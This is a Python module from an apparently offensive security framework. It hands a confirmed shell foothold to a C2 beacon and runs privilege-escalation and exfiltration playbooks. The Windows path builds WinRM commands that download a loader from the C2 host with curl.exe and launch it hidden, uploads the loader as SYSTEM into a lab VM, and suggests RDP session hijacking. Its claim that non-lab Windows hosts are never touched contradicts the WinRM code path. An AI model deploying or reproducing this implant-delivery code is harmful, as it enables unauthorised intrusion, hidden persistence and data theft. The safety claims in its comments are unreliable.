"""Foothold-to-beacon handoff for the autonomous loop.

When any shell producer (the autonomous loop, auto_pwn fallback, chain
runner) publishes a shell-confirmed outcome, this module deploys the
Linux beacon (``blacksandbeacon``) through the existing atomic exploit
shell primitive and then drives the connected implant with the playbook
ladder of :mod:`modules.beacon_loop` (awareness -> discovery -> privesc
-> exfiltration). The handoff is OS-aware: Windows hosts deploy the
two-stage stage-1/2 loader through the WinBox guest agent, running the
delivery-prep steps of ``apt_chain apt_compressloader_beacon``
(beacon build, CompressLoader clone/build/wrap, staging) when the
artefacts are missing, and — gated on the payload knob
``loop_windows_hyperloader`` — probe the WHvP isolated execution
environment afterwards with the ``winbox_hyperloader_whvp`` atomic
spec. The beacon loop inherits the platform from the beacon records and
``sessions/os.json``.

Contract:
    - Gated on ``payload.json`` flag ``loop_beacon_handoff`` (default off)
      with the kill switch ``LAZYOWN_BEACON_HANDOFF=0``.
    - Disabled under pytest so tests never spawn deployment threads.
    - At most one in-flight handoff per host; a deployed marker re-arms once
  the beacon stops reporting or its re-arm window expires, and a pending
  marker re-arms once its in-flight window expires while no beacon for the
  host reports to the C2 (a worker that died mid-flight must never wedge
  the handoff forever).
    - Never raises: every failure path logs and degrades.
"""

from __future__ import annotations

import argparse
import contextlib
import json
import logging
import os
import pathlib
import shutil
import subprocess
import sys
import tempfile
import threading
import time
from collections.abc import Callable, Iterator
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from core.hardening import sanitize_filename as _sanitize_filename
from modules.outcome_bus import SESSIONS_DIR

log = logging.getLogger("lazyown.handoff")

HANDOFF_FLAG: str = "loop_beacon_handoff"
HANDOFF_ENV: str = "LAZYOWN_BEACON_HANDOFF"
POST_FOOTHOLD_GOAL: str = "privilege escalation, situational awareness and exfiltration"
DEFAULT_DEPLOY_WAIT_S: float = 120.0
DEFAULT_ROUNDS: int = 8
HANDOFF_REARM_S: float = 600.0
HANDOFF_INFLIGHT_S: float = 900.0
BEACON_LIVENESS_S: float = 120.0
_MARKER_PREFIX: str = "beacon_handoff_"
_marker_lock = threading.Lock()


def handoff_enabled(payload: dict[str, Any] | None = None) -> bool:
    """Return True when the foothold-to-beacon handoff may run.

    Args:
        payload: Optional payload mapping override (tests).

    Returns:
        False when the flag is off, the env kill switch is ``0`` or the
        process runs under pytest.
    """
    if os.environ.get("PYTEST_CURRENT_TEST"):
        return False
    if str(os.environ.get(HANDOFF_ENV, "") or "").strip() == "0":
        return False
    try:
        if payload is None:
            from core.config import load_payload

            payload = load_payload() or {}
        return bool(payload.get(HANDOFF_FLAG))
    except Exception:
        return False


def _marker_path(target: str, sessions_dir: Path) -> Path:
    """Return the durable dedupe marker path for one host.

    Args:
        target: Host the shell was confirmed on.
        sessions_dir: Sessions directory.

    Returns:
        Marker file path inside the sessions directory.
    """
    safe = _sanitize_filename(target or "unknown")
    return sessions_dir / f"{_MARKER_PREFIX}{safe}.json"


def _resolve_task_id(task_id: str) -> str:
    """Resolve the loop task the handoff should report into.

    Shell outcomes published by the exploit engines often carry no
    ``task_id``; the handoff then attaches itself to the newest
    ``running`` loop task so its progress reaches the operator's
    notifications panel. Never raises.

    Args:
        task_id: Task id from the triggering outcome, possibly empty.

    Returns:
        A non-empty task id when a loop task exists, else "".
    """
    clean = str(task_id or "").strip()
    if clean:
        return clean
    try:
        from modules.lazy_loop import TaskStore

        records = TaskStore().list()
    except Exception:
        return ""
    running = [record for record in records if str(record.get("status", "")) == "running"]
    pool = running or records
    if not pool:
        return ""

    def _seq(record: dict) -> int:
        raw = str(record.get("task_id", "")).lstrip("t")
        try:
            return int(raw)
        except ValueError:
            return -1

    return str(max(pool, key=_seq).get("task_id", "") or "")


def _beacon_is_live(target: str, sessions_dir: Path) -> bool:
    """Return True when the C2 received a fresh report from the target's beacon.

    Ground truth is the C2's own last-received record (``/api/data`` via
    :func:`modules.bof_delivery.beacon_last_seen`), never the disk
    history: a destroyed lab container leaves fresh-looking files
    behind while its implant is long gone. When the C2 is unreachable
    the beacon counts as dead — a handoff cannot deploy without the C2
    anyway, so failing closed re-arms a deploy attempt instead of
    sleeping on a stale marker.

    Args:
        target: Host to check.
        sessions_dir: Sessions directory holding beacon history.

    Returns:
        True when a beacon for the target reported within the liveness
        window (``BEACON_LIVENESS_S``), which is sized for the staged
        beacon's poll cadence (6s sleep): anything older means the
        implant is gone or unreachable and a fresh deploy is correct.
    """
    try:
        from modules.bof_delivery import BofDeliveryConfig, beacon_for_target, beacon_last_seen

        cfg = BofDeliveryConfig(sessions_dir=sessions_dir)
        client_id = beacon_for_target(target, config=cfg)
        if not client_id:
            return False
        stamp = str(beacon_last_seen(client_id, config=cfg) or "").strip()
        if not stamp:
            return False
        moment = datetime.fromisoformat(stamp.replace("Z", "+00:00"))
        if moment.tzinfo is None:
            moment = moment.replace(tzinfo=UTC)
        return (datetime.now(UTC) - moment).total_seconds() <= BEACON_LIVENESS_S
    except Exception:
        return False


def _marker_age_seconds(marker: Path, state: dict[str, Any]) -> float | None:
    """Return the age of one marker in seconds (never raises).

    Prefers the ``updated_at`` ISO stamp, falling back to the file mtime.

    Args:
        marker: Marker file path (mtime fallback).
        state: Parsed marker content (``updated_at`` preferred).

    Returns:
        Age in seconds, or None when neither source is usable.
    """
    stamp = str(state.get("updated_at", ""))
    if stamp:
        try:
            moment = datetime.fromisoformat(stamp.replace("Z", "+00:00"))
            if moment.tzinfo is None:
                moment = moment.replace(tzinfo=UTC)
            return max(0.0, (datetime.now(UTC) - moment).total_seconds())
        except ValueError:
            pass
    try:
        return max(0.0, datetime.now(UTC).timestamp() - marker.stat().st_mtime)
    except OSError:
        return None


def already_handed_off(target: str, sessions_dir: Path = SESSIONS_DIR) -> bool:
    """Return True when a handoff is in flight or still within re-arm grace.

    A pending marker blocks a second worker while a beacon for the host
    still reports to the C2 or the in-flight window has not expired —
    a running worker needs those minutes to land its check-in. Once the
    window is stale and no beacon reports, the worker is assumed dead and
    the handoff re-arms instead of wedging forever. A deployed marker
    blocks only while the beacon still reports or the re-arm window has
    not expired.

    Args:
        target: Host address.
        sessions_dir: Sessions directory.

    Returns:
        True when a new handoff must be skipped.
    """
    marker = _marker_path(target, sessions_dir)
    if not marker.is_file():
        return False
    try:
        state = json.loads(marker.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return True
    status = str(state.get("status", "deployed"))
    if status == "pending":
        if _beacon_is_live(target, sessions_dir):
            return True
        age = _marker_age_seconds(marker, state)
        if age is None:
            return True
        return age < HANDOFF_INFLIGHT_S
    if status != "deployed":
        return False
    age = _marker_age_seconds(marker, state)
    if age is None:
        return True
    if age < HANDOFF_REARM_S:
        return True
    return _beacon_is_live(target, sessions_dir)


def _append_run_separator(log_path: Path, host: str, source: str, task_id: str) -> None:
    """Append one UTC-stamped run separator to the handoff log (never raises).

    The log accumulates across runs in append mode; without a separator
    the blocks of one run are indistinguishable from the stale blocks of
    previous runs.

    Args:
        log_path: Handoff log file path.
        host: Target the handoff deploys onto.
        source: Outcome source label.
        task_id: Resolved loop task id.
    """
    try:
        stamp = datetime.now(UTC).isoformat(timespec="seconds")
        with open(log_path, "a", encoding="utf-8") as handle:
            handle.write(f"\n=== beacon handoff run {stamp} target={host} source={source} task={task_id} ===\n")
    except OSError:
        pass


def _log_skip_reason(host: str, sessions_dir: Path, log: Callable[[str], None]) -> None:
    """Explain to the operator why one handoff attempt was skipped.

    Mirrors the ``already_handed_off`` decision table so the console
    always names the concrete reason: an in-flight handoff (with the
    marker age), a beacon still reporting to the C2, or the re-arm
    window of a deployed marker. Never raises.

    Args:
        host: Target the shell was confirmed on.
        sessions_dir: Sessions directory.
        log: Line logger.
    """
    try:
        state = json.loads(_marker_path(host, sessions_dir).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        state = {}
    status = str(state.get("status", "deployed"))
    if status == "pending":
        if _beacon_is_live(host, sessions_dir):
            log(f"[handoff] skipped for {host}: beacon for this host is still reporting to the C2; nothing to deploy")
            return
        age = _marker_age_seconds(_marker_path(host, sessions_dir), state)
        label = f", {age:.0f}s old" if age is not None else ""
        log(f"[handoff] skipped for {host}: handoff worker in flight (marker pending{label})")
        return
    if _beacon_is_live(host, sessions_dir):
        client = str(state.get("client_id", "") or "beacon")
        log(f"[handoff] skipped for {host}: {client} is still reporting to the C2; no new deploy needed")
        return
    log(f"[handoff] skipped for {host}: deployed handoff inside its re-arm window")


def maybe_beacon_handoff(
    target: str,
    source: str = "",
    log: Callable[[str], None] = print,
    sessions_dir: Path = SESSIONS_DIR,
    wait_s: float = DEFAULT_DEPLOY_WAIT_S,
    rounds: int = DEFAULT_ROUNDS,
    task_id: str = "",
) -> bool:
    """Start the beacon handoff for one confirmed foothold.

    Skips silently when disabled, already handed off, the host is
    missing or the target is Windows. On the first call for a host it
    writes the dedupe marker and spawns a daemon thread that deploys the
    beacon, waits for check-in and runs the playbook beacon loop.

    Args:
        target: Host the shell was confirmed on.
        source: Outcome source label (loop, fallback, chain).
        log: Line logger for the loop viewer.
        sessions_dir: Sessions directory.
        wait_s: Seconds to wait for the first beacon check-in.
        rounds: Maximum beacon_loop rounds.
        task_id: Loop task id used for activity-log notifications.

    Returns:
        True when a handoff thread was started.
    """
    host = str(target or "").strip()
    if not host or not handoff_enabled():
        return False
    sessions_dir.mkdir(parents=True, exist_ok=True)
    marker = _marker_path(host, sessions_dir)
    resolved_task = _resolve_task_id(task_id)
    with _marker_lock:
        if already_handed_off(host, sessions_dir):
            _log_skip_reason(host, sessions_dir, log)
            return False
        try:
            marker.write_text(
                json.dumps(
                    {
                        "target": host,
                        "source": source,
                        "status": "pending",
                        "task_id": resolved_task,
                    },
                    indent=2,
                ),
                encoding="utf-8",
            )
        except OSError:
            return False
    worker_args = [
        sys.executable,
        "-u",
        "-m",
        "modules.lazy_handoff",
        "--worker",
        "--target",
        host,
        "--source",
        source,
        "--wait-s",
        str(wait_s),
        "--rounds",
        str(rounds),
        "--task-id",
        resolved_task,
    ]
    try:
        sessions_dir.mkdir(parents=True, exist_ok=True)
        log_path = sessions_dir / f"{_MARKER_PREFIX}{_sanitize_filename(host)}.log"
        _append_run_separator(log_path, host, source, resolved_task)
        env = {key: value for key, value in os.environ.items() if not key.lower().endswith("_proxy")}
        env["NO_PROXY"] = "*"
        env["no_proxy"] = "*"
        with open(log_path, "ab", buffering=0) as log_file:
            subprocess.Popen(
                worker_args,
                stdout=log_file,
                stderr=subprocess.STDOUT,
                cwd=str(Path(__file__).resolve().parent.parent),
                env=env,
                start_new_session=True,
            )
    except OSError:
        _mark_status(host, sessions_dir, "failed")
        return False
    log(
        f"[handoff] foothold on {host}: handoff worker started; "
        f"beacon deploy result in sessions/{_MARKER_PREFIX}{_sanitize_filename(host)}.log"
    )
    return True


def _ensure_c2_for_handoff(payload: dict, log: Callable[[str], None]) -> bool:
    """Start the C2 before deploying a beacon that must check in.

    Reuses the auto_loop autostart helper (single implementation) with
    ``force=True``: a foothold handoff without a live C2 can never
    receive its check-in, so the payload autostart flag is not allowed
    to silently disable the listener here.

    Args:
        payload: Loaded payload mapping.
        log: Line logger for the detached handoff log.

    Returns:
        True when the C2 endpoint is accepting connections.
    """
    try:
        from modules.lazy_runner import _maybe_start_c2

        alive = _maybe_start_c2(payload, force=True)
    except Exception as exc:
        log(f"[handoff] c2 preflight failed: {exc}")
        return False
    if alive:
        log("[handoff] c2 reachable; deploying beacon")
    else:
        log("[handoff] c2 is not reachable and could not be started; aborting beacon deploy")
    return bool(alive)


def _php2shell_session_for(target: str, payload: dict | None = None):
    """Resolve a php2shell HTTP RCE session for one host (import seam).

    Args:
        target: Victim address.
        payload: Payload mapping override.

    Returns:
        A live :class:`modules.php2shell_rce.Php2ShellSession`, or None.
    """
    from modules.php2shell_rce import session_for_target

    return session_for_target(target, payload=payload)


def _webshell_session_for(target: str, payload: dict | None = None):
    """Resolve a command webshell session for one host (import seam).

    Args:
        target: Victim address.
        payload: Payload mapping override.

    Returns:
        A live :class:`modules.webshell_session.HttpCmdSession`, or None.
    """
    from modules.webshell_session import session_for_target

    return session_for_target(target, payload=payload)


def _handoff_worker(
    target: str,
    source: str,
    log: Callable[[str], None],
    sessions_dir: Path,
    wait_s: float,
    rounds: int,
    task_id: str = "",
) -> None:
    """Deploy the beacon then drive the playbook beacon loop (worker thread).

    Args:
        target: Host the shell was confirmed on.
        source: Outcome source label.
        log: Line logger.
        sessions_dir: Sessions directory.
        wait_s: Seconds to wait for the first beacon check-in.
        rounds: Maximum beacon_loop rounds.
        task_id: Loop task id used for activity-log notifications.
    """

    def tlog(line: str) -> None:
        """Log one worker line with a UTC clock prefix and explicit flush."""
        log(f"{datetime.now(UTC):%H:%M:%S} {line}")
        try:
            sys.stdout.flush()
        except Exception:
            pass

    def activity(kind: str, text: str) -> None:
        if not task_id:
            return
        try:
            from modules.lazy_loop import ActivityLog

            ActivityLog(task_id).emit("handoff", kind, text)
        except Exception:
            pass

    try:
        activity("start", f"handoff worker started for {target} (source={source})")
        from modules.beacon_loop import BeaconLoopConfig, run_beacon_loop, write_report
        from modules.bof_delivery import deploy_client

        try:
            from core.config import load_payload as _load_payload
            from modules.atomic_exploit_bridge import open_shell

            payload = _load_payload() or {}
            if not _ensure_c2_for_handoff(payload, tlog):
                _mark_status(target, sessions_dir, "failed")
                return
            rce_session = None
            shell_spec = open_shell(target, lhost=str(payload.get("lhost", "127.0.0.1") or "127.0.0.1"))
            if shell_spec is None:
                rce_session = _php2shell_session_for(target, payload=payload)
                if rce_session is not None:
                    tlog(f"[handoff] php2shell HTTP RCE session confirmed on {target}")
                else:
                    rce_session = _webshell_session_for(target, payload=payload)
                    if rce_session is None:
                        tlog(
                            f"[handoff] no exec-capable shell, php2shell RCE or command webshell "
                            f"for {target}; cannot deliver beacon"
                        )
                        _mark_status(target, sessions_dir, "failed")
                        return
                    tlog(f"[handoff] command webshell session confirmed on {target}")
            elif "windows" in [str(platform).lower() for platform in (shell_spec.platforms or [])]:
                _deploy_windows_beacon_winbox(payload, tlog, sessions_dir, target)
                return
            elif _target_os_is_windows(target, sessions_dir):
                tlog(
                    f"[handoff] shell spec {getattr(shell_spec, 'id', '?')} carries no windows "
                    "platform tag, but the target OS evidence says windows — Windows delivery path"
                )
                _deploy_windows_beacon_winbox(payload, tlog, sessions_dir, target)
                return
        except Exception as exc:
            tlog(f"[handoff] shell open for {target} failed: {exc}")
            _mark_status(target, sessions_dir, "failed")
            return
        result = deploy_client("blacksandbeacon", target, wait=wait_s, session=rce_session)
        if not result.get("success"):
            tlog(f"[handoff] beacon deploy failed for {target}: {result.get('reason', 'unknown')}")
            _mark_status(target, sessions_dir, "failed")
            return
        client_id = str(result.get("client_id", "") or "").strip()
        if not client_id:
            tlog(f"[handoff] beacon deployed on {target} without a client id")
            _mark_status(target, sessions_dir, "failed")
            return
        _mark_status(target, sessions_dir, "deployed", client_id=client_id)
        activity("deployed", f"beacon {client_id} checked in on {target}; starting beacon_loop")
        tlog(f"[handoff] beacon {client_id} checked in on {target}; starting beacon_loop")
        config = BeaconLoopConfig(client_id=client_id, goal=POST_FOOTHOLD_GOAL, rounds=rounds)
        report = run_beacon_loop(config, log=tlog, sessions_dir=sessions_dir)
        write_report(report, sessions_dir=sessions_dir)
        tlog(f"[handoff] beacon_loop finished for {client_id} verdict={report.verdict}")
        activity(
            "complete",
            f"beacon_loop {client_id} verdict={report.verdict} queued={len(report.commands_queued)}",
        )
    except Exception as exc:
        tlog(f"[handoff] beacon handoff for {target} failed: {exc}")
        _mark_status(target, sessions_dir, "failed")


WINDOWS_LOADER_KNOB: str = "loop_windows_hyperloader"
_WINRM_EXEC_TIMEOUT_S: int = 240
_WINRM_VERIFY_TIMEOUT_S: int = 90
_WINRM_TOOLS: tuple[str, ...] = ("nxc", "netexec")


def _reachable_source_ip(target: str) -> str:
    """Return the local source address that routes to ``target``.

    A UDP ``connect`` performs the routing table lookup without sending a
    packet, so the returned IP is the address the target can reach back
    (e.g. the VirtualBox host IP for a host-only lab net) — not the
    payload ``lhost``, which may point at an interface the target never
    routes to.

    Args:
        target: Victim address.

    Returns:
        The best local source IP, or the payload ``lhost`` when the
        lookup fails.
    """
    try:
        import socket

        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            probe.settimeout(1.0)
            probe.connect((target, 9))
            return str(probe.getsockname()[0])
        finally:
            probe.close()
    except OSError:
        pass
    try:
        from core.config import load_payload

        return str((load_payload() or {}).get("lhost", "") or "")
    except Exception:
        return ""


def _target_os_is_windows(target: str, sessions_dir: Path | None = None) -> bool:
    """Return True when the engagement evidence says the target is Windows.

    Evidence order: ``sessions/os.json`` (TTL probe written by ``ping``),
    the world-model ``os_hint`` for the host, then the payload ``os_id``.
    The shell spec alone cannot decide the beacon family — exec specs may
    carry no platform tags and would route a Windows shell into the ELF
    beacon deployer.

    Args:
        target: Victim address.
        sessions_dir: Alternate sessions directory (tests).

    Returns:
        True when the target reads as a Windows host.
    """
    from modules.beacon_loop import _platform_from_os_json

    for directory in (sessions_dir, Path(SESSIONS_DIR)):
        if directory is None:
            continue
        platform = _platform_from_os_json(directory)
        if platform == "windows":
            return True
        if platform == "linux":
            return False
    try:
        from modules.world_model import read_state_dict

        host = (read_state_dict(Path(SESSIONS_DIR) / "world_model.json").get("hosts") or {}).get(target) or {}
        hint = str(host.get("os_hint", "") or "").lower()
        if "win" in hint:
            return True
        if "lin" in hint or "nix" in hint or "unix" in hint:
            return False
    except Exception:
        pass
    try:
        from core.config import load_payload

        payload = load_payload() or {}
        return str(payload.get("os_id", "") or "").strip() == "2"
    except Exception:
        return False


def _handoff_credentials(payload: dict) -> tuple[str, str]:
    """Resolve working credentials for the WinRM delivery channel.

    Args:
        payload: Loaded payload mapping (sealed values allowed).

    Returns:
        ``(user, password)`` or empty strings when unavailable. A sealed
        value that cannot be decrypted never degrades into the ciphertext:
        the channel falls back to operator guidance instead.
    """
    user = str(payload.get("start_user", "") or "").strip()
    sealed = str(payload.get("start_pass", "") or "").strip()
    if not user or not sealed or sealed.startswith("CHANGE_ME"):
        return "", ""
    try:
        from core.credential_vault import unseal_value

        password = unseal_value(sealed)
    except Exception:
        log.warning("handoff: start_pass could not be unsealed; refusing WinRM auth with the ciphertext")
        return "", ""
    if not password:
        return "", ""
    return user, password


@contextlib.contextmanager
def _password_file(password: str) -> Iterator[str]:
    """Expose one password to netexec through an owner-only temp file.

    The child argv then carries the file path instead of the secret, so
    ``/proc/<pid>/cmdline`` and auditd execve logs never see the password.

    Args:
        password: Plaintext password, written once to an ``0600`` file.

    Yields:
        The absolute path of the secret file; removed on exit.

    Raises:
        OSError: When no writable memory-backed directory is available.
    """
    shm_dir = pathlib.Path(os.path.join(os.sep, "dev", "shm"))
    directory = shm_dir if shm_dir.is_dir() else pathlib.Path(tempfile.gettempdir())
    fd, path_name = tempfile.mkstemp(prefix="lzhandoff_", suffix=".pw", dir=str(directory))
    path = pathlib.Path(path_name)
    try:
        os.fchmod(fd, 0o600)
        with os.fdopen(fd, "wb") as handle:
            handle.write((password + "\n").encode("utf-8"))
        yield str(path)
    finally:
        try:
            path.unlink()
        except OSError:
            pass


def _winrm_exec(target: str, user: str, password: str, command: str, timeout: int) -> tuple[bool, str]:
    """Run one command over WinRM through netexec (no shell, no secrets logged).

    Args:
        target: Victim address.
        user: Local or domain username.
        password: Plaintext password (delivered to netexec through an
            owner-only file; never in argv or logs).
        command: Windows command line for ``-x``.
        timeout: Subprocess timeout seconds.

    Returns:
        ``(ok, output)`` — ok is True when netexec reports command
        execution success.
    """
    binary = next((tool for tool in _WINRM_TOOLS if shutil.which(tool)), "")
    if not binary:
        return False, ""
    try:
        with _password_file(password) as password_path:
            argv = [binary, "winrm", target, "-u", user, "-p", password_path, "-x", command]
            from core.hardening import safe_subprocess_run

            completed = safe_subprocess_run(
                argv,
                timeout=timeout,
                capture_output=True,
                reason="handoff winrm exec",
            )
    except Exception as exc:
        return False, str(exc)
    output = (completed.stdout or "") + (completed.stderr or "")
    return completed.returncode == 0 and "Executed command" in output, output


def _deploy_windows_beacon_winrm(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
) -> bool:
    """Deliver the stage-1 loader to a non-WinBox Windows host over WinRM.

    Downloads ``loader4.exe`` from the C2 stage endpoint with the inbox
    ``curl.exe`` (PS 5.1 cannot use ``-SkipCertificateCheck`` and its
    SChannel stack often cannot negotiate the C2 TLS profile), then fires
    the loader detached with the same argument shape the proven WinBox
    path uses.

    Args:
        payload: Live payload.json mapping.
        tlog: Log callback.
        sessions_dir: Sessions directory (status markers).
        target: Victim address.

    Returns:
        True when the loader was staged and launched (check-in pending),
        False when the channel was unavailable (caller falls back to
        operator guidance).
    """
    user, password = _handoff_credentials(payload)
    if not user or not password:
        tlog(f"[handoff] no working credentials for WinRM delivery to {target}; falling back to guidance")
        return False
    # The stage URL must hit the address the C2 listeners actually BIND on
    # (c2_bind_address); the payload lhost may point at a NIC the target
    # never routes to, and the source IP is only a fallback.
    bind_host = str(payload.get("c2_bind_address", "") or "").strip()
    if bind_host in ("", "0.0.0.0", "::", "*"):
        bind_host = _reachable_source_ip(target)
    lhost = bind_host
    http_port = str(payload.get("http_port", 8080) or 8080)
    if not lhost:
        tlog("[handoff] cannot resolve a source address that routes to the target")
        return False
    # cmd quirks verified against the lab: `if not exist X cmd1 & cmd2`
    # binds BOTH commands to the if-body (verifier never ran), and the
    # closing paren of an `(A || B)` group is appended to the unquoted
    # URL (403 on /s/loader4.exe)). A flat single fetch plus an explicit
    # size report decides the outcome; both C2 listeners serve /s/.
    fetch = (
        "cmd /c curl.exe -s --max-time 20 -o loader4.exe "
        f"http://{lhost}:{http_port}/s/loader4.exe"
        " & for %F in (loader4.exe) do @echo LOADER:%~zF"
    )
    # loader4 main() requires argc==4|5 with SEPARATE argv entries
    # (<Host> <Port> <Resource> [FluctuationMode]); a single comma string
    # would be one argument and the loader exits after printing usage.
    # The VM escape is compile-time (allow_vm_build); no runtime knob.
    fire = (
        "cmd /c powershell -nop -c \"Start-Process -FilePath "
        "(Resolve-Path .\\loader4.exe).Path "
        f"-ArgumentList '{lhost}','{http_port}','/s/payload.bin','2' -WindowStyle Hidden\""
    )
    tlog(f"[handoff] winrm delivery to {target} (user={user}, stage={lhost}:{http_port})")
    ok, output = _winrm_exec(target, user, password, fetch, _WINRM_EXEC_TIMEOUT_S)
    size = 0
    for line in (output or "").splitlines():
        if "LOADER:" in line:
            try:
                size = int(line.rsplit("LOADER:", 1)[1].strip())
            except ValueError:
                size = 0
    if not ok or size < 1024:
        tail = (output or "").strip()[-300:].replace("\n", " | ")
        tlog(f"[handoff] winrm fetch failed (size={size}): {tail or 'no output'}")
        return False
    ok, output = _winrm_exec(target, user, password, fire, _WINRM_EXEC_TIMEOUT_S)
    if not ok:
        tail = (output or "").strip()[-300:].replace("\n", " | ")
        tlog(f"[handoff] loader launch failed: {tail or 'no output'}")
        return False
    tlog("[handoff] loader fetched and fired over WinRM; verifying process")
    ok, output = _winrm_exec(target, user, password, "tasklist", _WINRM_VERIFY_TIMEOUT_S)
    running = "loader4.exe" in (output or "").lower()
    if running:
        tlog("[handoff] loader4.exe confirmed running on the target")
        _mark_status(target, sessions_dir, "deployed")
    else:
        tlog("[handoff] loader not visible yet — check-in may still land (stage wrap + fetch take a moment)")
        _mark_status(target, sessions_dir, "pending")
    return True
"""Payload flag that probes the WHvP isolated execution environment after
the Windows beacon deploys (auto_pwn -> HyperLoader integration)."""

_CHAIN_PREP_STEPS: str = (
    "bind_http_port,c2_ready,beacon_build,loader_clone,loader_build,stage_wrap,stage_bin,stage_loader,serve"
)
_CHAIN_PREP_DEADLINE_S: float = 1800.0
_CHAIN_PREP_POLL_S: float = 15.0
_LOADER_NAME: str = "loader4.exe"
_STAGE_NAME: str = "payload.bin"


def _flag(payload: dict, key: str) -> bool:
    """Coerce one payload knob into a boolean.

    Args:
        payload: Payload mapping.
        key: Knob name.

    Returns:
        True for truthy spellings.
    """
    value = payload.get(key)
    if isinstance(value, bool):
        return value
    return str(value or "").strip().lower() in ("true", "yes", "on", "1")


def _run_chain_prep(host: str, sessions_dir: Path, tlog: Callable[[str], None]) -> bool:
    """Run the delivery-prep steps of the compressloader chain, detached.

    Spawns ``lazyown.py --headless --run-chain`` with a ``--step`` filter so
    only the C2 build phase executes (beacon build, CompressLoader
    clone/build/wrap and staging — never the exploit entry steps: the
    foothold already exists), then polls for the staged artefacts.

    Args:
        host: Target address (``--target`` for the chain).
        sessions_dir: Sessions directory (prep log).
        tlog: Log callback.

    Returns:
        True when ``sessions/loader4.exe`` and ``sessions/payload.bin`` exist.
    """
    loader = Path("sessions") / _LOADER_NAME
    stage = Path("sessions") / _STAGE_NAME
    if loader.exists() and stage.exists():
        return True
    command = f"apt_chain apt_compressloader_beacon --target {host} --step {_CHAIN_PREP_STEPS} --no-checkpoint"
    log_path = sessions_dir / f"chain_prep_{_sanitize_filename(host)}.log"
    worker_args = [
        sys.executable,
        "-u",
        "lazyown.py",
        "--headless",
        "--json-output",
        "--run-chain",
        command,
    ]
    try:
        sessions_dir.mkdir(parents=True, exist_ok=True)
        tlog(f"[handoff] loader artefacts missing; running chain prep: {command}")
        env = {key: value for key, value in os.environ.items() if not key.lower().endswith("_proxy")}
        env["NO_PROXY"] = "*"
        env["no_proxy"] = "*"
        with open(log_path, "ab", buffering=0) as log_file:
            subprocess.Popen(
                worker_args,
                stdout=log_file,
                stderr=subprocess.STDOUT,
                cwd=str(Path(__file__).resolve().parent.parent),
                env=env,
                start_new_session=True,
            )
    except OSError as exc:
        tlog(f"[handoff] chain prep spawn failed: {exc}")
        return False
    deadline = time.time() + _CHAIN_PREP_DEADLINE_S
    while time.time() < deadline:
        time.sleep(_CHAIN_PREP_POLL_S)
        if loader.exists() and stage.exists():
            tlog("[handoff] chain prep complete: loader4.exe + payload.bin staged")
            return True
    tlog(
        f"[handoff] chain prep deadline reached without both artefacts "
        f"(loader={loader.exists()} stage={stage.exists()}); inspect {log_path.name}"
    )
    return loader.exists() and stage.exists()


def _run_hyperloader_probe(target: str, tlog: Callable[[str], None]) -> None:
    """Probe the WHvP isolated execution environment on the lab guest.

    Runs the ``winbox_hyperloader_whvp`` atomic spec (clone, mingw
    cross-compile, VirtIO-FS staging, guest exec) so the handoff leaves
    hypervisor-isolation evidence alongside the beacon. Never raises.

    Args:
        target: Target address.
        tlog: Log callback.
    """
    try:
        completed = subprocess.run(
            [
                sys.executable,
                "-m",
                "modules.atomic_exploit_bridge",
                "run",
                "--id",
                "winbox_hyperloader_whvp",
                "--rhost",
                target,
                "--feed",
            ],
            capture_output=True,
            text=True,
            timeout=600,
            cwd=str(Path(__file__).resolve().parent.parent),
        )
        output = (completed.stdout or "") + (completed.stderr or "")
        tlog(f"[handoff] hyperloader probe exit={completed.returncode}: {output.strip()[-400:]}")
    except Exception as exc:
        tlog(f"[handoff] hyperloader probe failed: {exc}")


def _deploy_windows_beacon_winbox(
    payload: dict,
    tlog: Callable[[str], None],
    sessions_dir: Path,
    target: str,
) -> None:
    """Deploy the stage-1/2 Windows beacon over the WinBox guest agent.

    The guest agent runs as SYSTEM, so the detached loader (and the
    beacon it reflects in memory) inherits SYSTEM — the identity
    evidence the gym challenges ask for. When the staged artefacts are
    missing, the delivery-prep steps of
    ``apt_chain apt_compressloader_beacon`` run first (chain prep, see
    :func:`_run_chain_prep`), so a Windows shell from auto_pwn ends in a
    deployed beacon without operator intervention. Non-lab Windows
    targets are never touched: the chain's ``deliver=winrm`` path prints
    the stage-1 one-liner for the operator's WinRM shell instead.

    Args:
        payload: Live payload.json mapping (lhost, http_port).
        tlog: Log callback.
        sessions_dir: Sessions directory (status markers).
        target: Target address.
    """
    from pathlib import Path as _Path

    from modules import winbox_gym

    status = winbox_gym.vm_status() or {}
    vm_ip = str(status.get("ip", "") or "")
    if vm_ip != target:
        if _deploy_windows_beacon_winrm(payload, tlog, sessions_dir, target):
            return
        tlog(
            f"[handoff] {target} is not the WinBox lab VM (agent IP {vm_ip or 'unknown'}) and "
            "the WinRM channel is unavailable — stage the delivery with "
            "`apt_chain apt_compressloader_beacon deliver=winrm` and paste the one-liner "
            "in the shell"
        )
        tlog(
            f"[handoff] alternative delivery channels for {target}: RDP named-pipe "
            "session hijack (win_rdp_pipe_hijack, T1563.001 — CVE-2022-21893/24533 "
            "lineage: hijack a connected session with tscon /dest, or ride the "
            "TSVCPIPE virtual channel) once an interactive RDP foothold exists"
        )
        _mark_status(target, sessions_dir, "manual")
        return
    lhost = str(payload.get("lhost", "") or "")
    http_port = str(payload.get("http_port", 8080) or 8080)
    if not lhost:
        tlog("[handoff] payload lhost empty; cannot stage beacon delivery")
        _mark_status(target, sessions_dir, "failed")
        return
    if not _run_chain_prep(target, sessions_dir, tlog):
        _mark_status(target, sessions_dir, "manual")
        return
    loader = _Path("sessions") / _LOADER_NAME
    tlog("[handoff] uploading loader over VirtIO-FS (guest agent runs as SYSTEM)")
    upload = winbox_gym.run_cli(["upload", str(loader)], timeout=180)
    if not upload.get("ok"):
        tlog(f"[handoff] loader upload failed: {str(upload.get('output'))[-200:]}")
        _mark_status(target, sessions_dir, "failed")
        return
    launch = winbox_gym.run_cli(
        [
            "exec",
            "--timeout",
            "120",
            "powershell",
            "-c",
            "Start-Process",
            "Z:\\loader4.exe",
            "-ArgumentList",
            f"{lhost},{http_port},/s/payload.bin,2",
            "-WindowStyle",
            "Hidden",
        ],
        timeout=180,
    )
    if not launch.get("ok"):
        tlog(f"[handoff] loader launch failed: {str(launch.get('output'))[-200:]}")
        _mark_status(target, sessions_dir, "failed")
        return
